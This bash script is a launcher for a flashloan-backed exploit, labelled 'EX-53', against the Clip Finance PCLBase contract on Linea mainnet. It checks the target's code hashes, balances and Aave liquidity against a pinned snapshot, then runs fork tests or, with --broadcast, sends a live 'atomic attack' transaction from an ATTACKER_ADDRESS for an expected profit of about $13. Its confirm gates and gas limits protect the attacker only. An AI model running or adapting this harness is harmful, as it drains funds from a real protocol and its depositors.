#!/usr/bin/env bash
# EX-53 — Clip Finance PCLBase 0x7811 fee/residual sweep (Linea mainnet, chain id 59144).
# GUARDED launcher: preflight + dry-run default + chain-id/codehash/state checks + confirm gate.
# VERDICT: GO (executable_within_budget) at current pinned state. Never put keys or
# key-bearing RPC URLs in files; export RPC_URL / PRIVATE_KEY in env only.
set -euo pipefail
cd "$(dirname "$0")"

MODE="${1:---dry-run}"
if [[ "$MODE" != "--dry-run" && "$MODE" != "--broadcast" ]]; then
  echo "Usage: $0 [--dry-run|--broadcast]" >&2
  exit 2
fi

PCL="0x7811D7B33747F854cf918b9b64Ee4531944467C0"
HYP="0xEEea7dD3c998aFd9f298C041E4AA8A3c41b02A6C"
USDC="0x176211869cA2b568f2A7D4EE941E073a821EE1ff"
USDT="0xA219439258ca9da29E9Cc4cE5596924745e12B93"
POOL="0x6a72F4F191720c411Cd1fF6A5EA8DeDEC3A64771"
PCL_IMPL="0xc65b03f5bb2cf07f3ceabe6094cc6971cf6fe407"
HYP_IMPL="0xed0ffb4f9fa1650789a0d801ec0b7e876470ec05"
EXPECTED_PROXY_HASH="0xb4ff3c7f8bbe9518ecec5052cc80b6547415b83e48b6cb963c773e5f21484356"
EXPECTED_PCL_IMPL_HASH="0x04d7e8861240bcc207b5648119d07971a16687c6375661c5acafb9c1c793fece"
EXPECTED_HYP_IMPL_HASH="0x7db1027f851a9982024efc2f5503c876736b108f00cdf973ec7ee7d82b1f7673"
EXPECTED_POOL_HASH="0x5cf79f29cf5eb5f028a5028802f66f9426a51372d449475544b6fca53d008e1d"
AAVE_POOL="0xc47b8C00b0f69a36fa203Ffeac0334874574a8Ac"
EXPECTED_AAVE_POOL_HASH="0xfc2e5683e048bb799a17deea8642da36acf2f4f6732becef44589d12e41f7b26"
EXPECTED_AAVE_IMPL="0xb077ca6f343dcebf37bc9f8113692b9a4cf1bfc2"
PIN_BLOCK="${PIN_BLOCK:-32957423}"
MAX_GAS_PRICE_WEI="${MAX_GAS_PRICE_WEI:-800000000}"   # 0.8 gwei; break-even $5 net ~0.866 gwei at 5.6M gas

: "${RPC_URL:?set RPC_URL to a full Linea mainnet read RPC (chain id 59144); env only}"
export FOUNDRY_OUT="${FOUNDRY_OUT:-/tmp/ex53_out}"
export FOUNDRY_CACHE_PATH="${FOUNDRY_CACHE_PATH:-/tmp/ex53_cache}"

preflight() {
  echo "== EX-53 Clip Finance preflight (read-only) =="
  local chain head head_ts now age gp
  chain=$(cast chain-id --rpc-url "$RPC_URL")
  [[ "$chain" == "59144" ]] || { echo "ABORT: chain id=$chain, expected 59144 (Linea)" >&2; exit 1; }
  head=$(cast block-number --rpc-url "$RPC_URL")
  head_ts=$(cast block "$head" --field timestamp --rpc-url "$RPC_URL")
  now=$(date +%s)
  age=$((now - head_ts))
  echo "chain_id=59144 head_block=$head head_ts=$head_ts age_s=$age"
  [[ "$age" -le 900 ]] || { echo "ABORT: Linea head stale (${age}s old)" >&2; exit 1; }

  gp=$(cast gas-price --rpc-url "$RPC_URL")
  echo "network_gas_price_wei=$gp chosen_GAS_PRICE=${GAS_PRICE:-0.1gwei (broadcast default legacy)}"
  if [[ "$MODE" == "--broadcast" ]]; then
    effective_gp="${GAS_PRICE:-0.1gwei}"
    gp_wei=$(cast --to-wei "$effective_gp" 2>/dev/null || echo "$gp")
    if (( gp_wei > MAX_GAS_PRICE_WEI )); then
      echo "ABORT: effective gas price $effective_gp ($gp_wei wei) > MAX_GAS_PRICE_WEI $MAX_GAS_PRICE_WEI; net <\$5" >&2
      exit 1
    fi
  elif (( gp > MAX_GAS_PRICE_WEI )); then
    echo "WARNING: network gas estimate $gp wei > $MAX_GAS_PRICE_WEI; broadcast defaults to GAS_PRICE=0.1gwei (observed accepted at 0.036-0.05 gwei)."
  fi

  local ph pih hh hih po
  ph=$(cast keccak "$(cast code "$PCL" --rpc-url "$RPC_URL")")
  hh=$(cast keccak "$(cast code "$HYP" --rpc-url "$RPC_URL")")
  pih=$(cast keccak "$(cast code "$PCL_IMPL" --rpc-url "$RPC_URL")")
  hih=$(cast keccak "$(cast code "$HYP_IMPL" --rpc-url "$RPC_URL")")
  po=$(cast keccak "$(cast code "$POOL" --rpc-url "$RPC_URL")")
  [[ "$ph" == "$EXPECTED_PROXY_HASH" ]] || { echo "ABORT: PCL proxy codehash changed: $ph" >&2; exit 1; }
  [[ "$hh" == "$EXPECTED_PROXY_HASH" ]] || { echo "ABORT: HYP proxy codehash changed: $hh" >&2; exit 1; }
  [[ "$pih" == "$EXPECTED_PCL_IMPL_HASH" ]] || { echo "ABORT: PCL impl codehash changed: $pih" >&2; exit 1; }
  [[ "$hih" == "$EXPECTED_HYP_IMPL_HASH" ]] || { echo "ABORT: HYP impl codehash changed: $hih" >&2; exit 1; }
  [[ "$po" == "$EXPECTED_POOL_HASH" ]] || { echo "ABORT: underlying pool codehash changed: $po" >&2; exit 1; }

  local slot pimpl himpl
  slot=$(cast storage "$PCL" 0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc --rpc-url "$RPC_URL")
  pimpl="0x${slot: -40}"
  slot=$(cast storage "$HYP" 0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc --rpc-url "$RPC_URL")
  himpl="0x${slot: -40}"
  [[ "${pimpl,,}" == "${PCL_IMPL,,}" ]] || { echo "ABORT: PCL EIP-1967 impl changed to $pimpl" >&2; exit 1; }
  [[ "${himpl,,}" == "${HYP_IMPL,,}" ]] || { echo "ABORT: HYP EIP-1967 impl changed to $himpl" >&2; exit 1; }
  echo "codehashes_ok PCL_proxy_hash=$ph PCL_impl=$pimpl HYP_impl=$himpl"

  local dep hyp busy t1 rate pending trew h0 h1 hs pcl_usdc pcl_usdt hyp_usdc hyp_usdt
  dep=$(cast call "$PCL" "depositToken()(address)" --rpc-url "$RPC_URL" | tr 'A-F' 'a-f')
  hyp=$(cast call "$PCL" "liquidityHypervisor()(address)" --rpc-url "$RPC_URL" | tr 'A-F' 'a-f')
  [[ "$dep" == "${USDC,,}" ]] || { echo "ABORT: depositToken changed to $dep" >&2; exit 1; }
  [[ "$hyp" == "${HYP,,}" ]] || { echo "ABORT: liquidityHypervisor changed to $hyp" >&2; exit 1; }
  busy=$(cast call "$USDC" "balanceOf(address)(uint256)" "$PCL" --rpc-url "$RPC_URL" | awk '{print $1}')
  pcl_usdt=$(cast call "$USDT" "balanceOf(address)(uint256)" "$PCL" --rpc-url "$RPC_URL" | awk '{print $1}')
  hyp_usdc=$(cast call "$USDC" "balanceOf(address)(uint256)" "$HYP" --rpc-url "$RPC_URL" | awk '{print $1}')
  hyp_usdt=$(cast call "$USDT" "balanceOf(address)(uint256)" "$HYP" --rpc-url "$RPC_URL" | awk '{print $1}')
  t1=$(cast call "$PCL" "totalSupply(uint256)(uint256)" 1 --rpc-url "$RPC_URL" | awk '{print $1}')
  rate=$(cast call "$PCL" "compoundShareRate()(uint256)" --rpc-url "$RPC_URL" | awk '{print $1}')
  pending=$(cast call "$PCL" "getAllPendingReward()(uint256)" --rpc-url "$RPC_URL" | awk '{print $1}')
  trew=$(cast call "$PCL" "totalRewards()(uint256)" --rpc-url "$RPC_URL" | awk '{print $1}')
  h0=$(cast call "$HYP" "getTotalAmounts()(uint256,uint256,uint128)" --rpc-url "$RPC_URL" --json | jq -r '.[0]')
  h1=$(cast call "$HYP" "getTotalAmounts()(uint256,uint256,uint128)" --rpc-url "$RPC_URL" --json | jq -r '.[1]')
  hs=$(cast call "$HYP" "totalSharesIssued()(uint256)" --rpc-url "$RPC_URL" | awk '{print $1}')
  echo "depositToken=$dep hypervisor=$hyp"
  echo "PCL_USDC=$busy PCL_USDT=$pcl_usdt HYP_USDC=$hyp_usdc HYP_USDT=$hyp_usdt"
  echo "totalSupply1=$t1 rate=$rate pending=$pending totalRewards=$trew"
  echo "HYP_totalAmounts=($h0,$h1,..) HYP_shares=$hs"

  # Abort if target state moved since pinned snapshot (prior sweep / new deposit / fee price change).
  [[ "$busy" == "0" ]] || { echo "ABORT: PCL idle USDC changed (expected 0)" >&2; exit 1; }
  [[ "$pcl_usdt" == "363" ]] || { echo "ABORT: PCL idle USDT changed (expected 363)" >&2; exit 1; }
  [[ "$hyp_usdc" == "236070" && "$hyp_usdt" == "9563" ]] || { echo "ABORT: HYP token balances changed" >&2; exit 1; }
  [[ "$t1" == "222083473" ]] || { echo "ABORT: PCL totalSupply(1) changed (expected 222083473)" >&2; exit 1; }
  [[ "$rate" == "1054767541165228349" ]] || { echo "ABORT: compoundShareRate changed" >&2; exit 1; }
  [[ "$pending" == "1834202522751340136" ]] || { echo "ABORT: pending reward changed" >&2; exit 1; }
  [[ "$trew" == "84974471866377369" ]] || { echo "ABORT: totalRewards changed" >&2; exit 1; }
  [[ "$h0" == "236070" && "$h1" == "289596368" && "$hs" == "288689050" ]] || { echo "ABORT: HYP getTotalAmounts/shares changed" >&2; exit 1; }
  local aave_hash aave_slot aave_impl premium at_usdc at_usdt
  aave_hash=$(cast keccak "$(cast code "$AAVE_POOL" --rpc-url "$RPC_URL")")
  [[ "$aave_hash" == "$EXPECTED_AAVE_POOL_HASH" ]] || { echo "ABORT: Aave Pool proxy codehash changed: $aave_hash" >&2; exit 1; }
  aave_slot=$(cast storage "$AAVE_POOL" 0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc --rpc-url "$RPC_URL")
  aave_impl="0x${aave_slot: -40}"
  [[ "${aave_impl,,}" == "${EXPECTED_AAVE_IMPL,,}" ]] || { echo "ABORT: Aave Pool impl changed to $aave_impl" >&2; exit 1; }
  premium=$(cast call "$AAVE_POOL" "FLASHLOAN_PREMIUM_TOTAL()(uint128)" --rpc-url "$RPC_URL" | awk '{print $1}')
  [[ "$premium" == "5" ]] || { echo "ABORT: Aave flashloan premium changed to $premium (expected 5 bps)" >&2; exit 1; }
  at_usdc=$(cast call "$USDC" "balanceOf(address)(uint256)" 0x374D7860c4f2f604De0191298dD393703Cce84f3 --rpc-url "$RPC_URL" | awk '{print $1}')
  at_usdt=$(cast call "$USDT" "balanceOf(address)(uint256)" 0x88231dfEC71D4FF5c1e466D08C321944A7adC673 --rpc-url "$RPC_URL" | awk '{print $1}')
  (( at_usdc >= ${B0_USDC:-55000000} && at_usdt >= ${B1_USDT:-2455000000} )) || { echo "ABORT: Aave flashloan liquidity below requested borrow" >&2; exit 1; }
  echo "aave_pool_ok impl=$aave_impl premium_bps=$premium liquidity_usdc=$at_usdc liquidity_usdt=$at_usdt"
  echo "state_ok: pinned snapshot matches; expected helper gross profit with Aave flashloan (55 USDC + 2455 USDT borrow) 13,048,598 units (\$13.0486); own capital 12 USDC + 481 USDT"
}

case "$MODE" in
  --dry-run)
    preflight
    echo "[dry-run] Fork tests at Linea block $PIN_BLOCK"
    forge test --match-path test/EX53Fork.t.sol --fork-url "$RPC_URL" --fork-block-number "$PIN_BLOCK" -vv
    echo "[dry-run] Broadcaster script simulation (DRY_RUN=1, in-memory token deal, no key)"
    DRY_RUN=1 ATTACKER_ADDRESS="${ATTACKER_ADDRESS:-0x000000000000000000000000000000000000bEEF}" \
      forge script script/EX53ClipSweep.s.sol:EX53ClipSweep \
      --rpc-url "$RPC_URL" --fork-block-number "$PIN_BLOCK" -vvv
    echo "DRY-RUN COMPLETE. No transaction broadcast."
    ;;
  --broadcast)
    : "${PRIVATE_KEY:?set PRIVATE_KEY in env only (never commit or paste)}"
    [[ "${CONFIRM_BROADCAST:-}" == "YES_I_UNDERSTAND" ]] || { echo "ABORT: set CONFIRM_BROADCAST=YES_I_UNDERSTAND to broadcast" >&2; exit 1; }
    BROADCAST_RPC_URL="${BROADCAST_RPC_URL:-$RPC_URL}"
    preflight
    bcast_chain=$(cast chain-id --rpc-url "$BROADCAST_RPC_URL")
    [[ "$bcast_chain" == "59144" ]] || { echo "ABORT: BROADCAST_RPC_URL chain id=$bcast_chain expected 59144" >&2; exit 1; }
    signer=$(cast wallet address --private-key "$PRIVATE_KEY")
    ATTACKER_ADDRESS="${ATTACKER_ADDRESS:-$signer}"
    [[ "${ATTACKER_ADDRESS,,}" == "${signer,,}" ]] || { echo "ABORT: ATTACKER_ADDRESS != PRIVATE_KEY address ($signer)" >&2; exit 1; }
    a0="${A0_USDC:-12000000}"; a1="${A1_USDT:-481000000}"
    bal_u=$(cast call "$USDC" "balanceOf(address)(uint256)" "$signer" --rpc-url "$RPC_URL" | awk '{print $1}')
    bal_t=$(cast call "$USDT" "balanceOf(address)(uint256)" "$signer" --rpc-url "$RPC_URL" | awk '{print $1}')
    (( bal_u >= a0 && bal_t >= a1 )) || { echo "ABORT: signer lacks USDC/USDT (need $a0/$a1 units; has $bal_u/$bal_t)" >&2; exit 1; }
    echo "  broadcast_rpc=$BROADCAST_RPC_URL (Linea sequencer FCFS private mempool; use own/private Infura/Alchemy/QuickNode node; no Flashbots on Linea)"
    echo "  signer=$signer a0=$a0 a1=$a1 borrow=${B0_USDC:-55000000}/${B1_USDT:-2455000000} minProfit=${MIN_PROFIT_UNITS:-12000000}"
    echo "  CONFIRM_BROADCAST accepted; broadcasting helper deploy + 2 approvals + atomic attack..."
    GAS_PRICE="${GAS_PRICE:-0.1gwei}"
    echo "  gas_price=$GAS_PRICE (legacy tx; set GAS_PRICE=... to override; observed Linea accepts 0.036-0.05 gwei)"
    gas_args=(--legacy --with-gas-price "$GAS_PRICE")
    DRY_RUN=0 ATTACKER_ADDRESS="$ATTACKER_ADDRESS" \
      forge script script/EX53ClipSweep.s.sol:EX53ClipSweep \
      --rpc-url "$BROADCAST_RPC_URL" --broadcast "${gas_args[@]}" -vvv
    echo "BROADCAST complete. Verify on https://lineascan.build/address/$PCL (and helper in log)."
    ;;
esac
